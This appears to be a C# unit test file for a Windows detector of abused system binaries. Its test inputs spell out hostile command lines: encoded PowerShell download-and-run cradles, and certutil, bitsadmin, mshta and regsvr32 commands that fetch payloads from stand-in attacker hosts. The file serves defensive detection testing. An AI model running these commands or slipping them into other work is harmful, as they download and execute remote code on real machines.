using System;
using Xunit;
using SysGuard.Backend.Services.Native;

namespace SysGuard.Tests
{
    [Trait("Category", "Unit")]
    public class LolBinInspectorTests
    {
        [Theory]
        [InlineData("powershell.exe", @"C:\Windows\System32\powershell.exe", "powershell.exe -ExecutionPolicy Bypass -NoProfile -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AZQB4AGEAbQBwAGwAZQAuAGMAbwBtAC8AcAAuAHAAcwAxACcAKQA=")]
        [InlineData("pwsh.exe", @"C:\Program Files\PowerShell\7\pwsh.exe", "pwsh.exe -e aQBlAHgAKAAoAG4AZQB3AC0AbwBiAGoAZQBjAHQAIABzAHkAcwB0AGUAbQAuAG4AZQB0AC4AdwBlAGIAYwBsAGkAZQBuAHQAKQAuAGQAbwB3AG4AbABvAGEAZABzAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwBtAGEAbAB3AGEAcgBlAC4AcABzADEAJwApACkA")]
        public void Inspect_EncodedPowerShell_DetectsThreatWithHighConfidence(string proc, string path, string commandLine)
        {
            var finding = LolBinInspector.Inspect(proc, path, commandLine);

            Assert.NotNull(finding);
            Assert.Equal("High", finding.Confidence);
            Assert.Contains("PowerShell", finding.Technique);
            Assert.NotNull(finding.DecodedPayload);
        }

        [Fact]
        public void Inspect_CertutilDownload_DetectsThreat()
        {
            string commandLine = "certutil.exe -urlcache -split -f http://evil.com/payload.exe payload.exe";
            var finding = LolBinInspector.Inspect("certutil.exe", @"C:\Windows\System32\certutil.exe", commandLine);

            Assert.NotNull(finding);
            Assert.Equal("High", finding.Confidence);
            Assert.Contains("Certutil", finding.Technique);
            Assert.Contains("T1105", finding.Technique);
        }

        [Fact]
        public void Inspect_MshtaExecution_DetectsThreat()
        {
            string commandLine = "mshta.exe http://malicious.site/payload.hta";
            var finding = LolBinInspector.Inspect("mshta.exe", @"C:\Windows\System32\mshta.exe", commandLine);

            Assert.NotNull(finding);
            Assert.Equal("High", finding.Confidence);
            Assert.Contains("Mshta", finding.Technique);
            Assert.Contains("T1218.005", finding.Technique);
        }

        [Fact]
        public void Inspect_Rundll32JavaScript_DetectsThreat()
        {
            string commandLine = "rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication \";document.write();";
            var finding = LolBinInspector.Inspect("rundll32.exe", @"C:\Windows\System32\rundll32.exe", commandLine);

            Assert.NotNull(finding);
            Assert.Equal("High", finding.Confidence);
            Assert.Contains("Rundll32", finding.Technique);
        }

        [Fact]
        public void Inspect_BitsadminTransfer_DetectsThreat()
        {
            string commandLine = "bitsadmin.exe /transfer myJob /download /priority normal http://c2.server/drop.exe C:\\temp\\drop.exe";
            var finding = LolBinInspector.Inspect("bitsadmin.exe", @"C:\Windows\System32\bitsadmin.exe", commandLine);

            Assert.NotNull(finding);
            Assert.Equal("High", finding.Confidence);
            Assert.Contains("BITS", finding.Technique);
            Assert.Contains("T1197", finding.Technique);
        }

        [Fact]
        public void Inspect_Regsvr32Scrobj_DetectsThreat()
        {
            string commandLine = "regsvr32.exe /s /u /n /i:http://evil.com/script.sct scrobj.dll";
            var finding = LolBinInspector.Inspect("regsvr32.exe", @"C:\Windows\System32\regsvr32.exe", commandLine);

            Assert.NotNull(finding);
            Assert.Equal("High", finding.Confidence);
            Assert.Contains("Regsvr32", finding.Technique);
            Assert.Contains("T1218.010", finding.Technique);
        }

        [Theory]
        [InlineData("notepad.exe", @"C:\Windows\notepad.exe", "notepad.exe C:\\Users\\user\\Documents\\notes.txt")]
        [InlineData("git.exe", @"C:\Program Files\Git\cmd\git.exe", "git commit -m \"fix typo in readme\"")]
        [InlineData("code.exe", @"C:\Users\user\AppData\Local\Programs\Microsoft VS Code\Code.exe", "code . --verbose")]
        [InlineData("chrome.exe", @"C:\Program Files\Google\Chrome\Application\chrome.exe", "\"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe\" --profile-directory=Default")]
        public void Inspect_BenignCommands_AreClassifiedClean(string proc, string path, string commandLine)
        {
            var finding = LolBinInspector.Inspect(proc, path, commandLine);

            Assert.Null(finding);
        }

        [Fact]
        public void Inspect_OverlyLongCommand_TruncatesSafelyWithoutCrashing()
        {
            string hugeCommand = "powershell.exe " + new string('A', 30000);
            var finding = LolBinInspector.Inspect("powershell.exe", @"C:\Windows\System32\powershell.exe", hugeCommand);

            // Large string processed safely without throwing
            Assert.True(true);
        }
    }
}
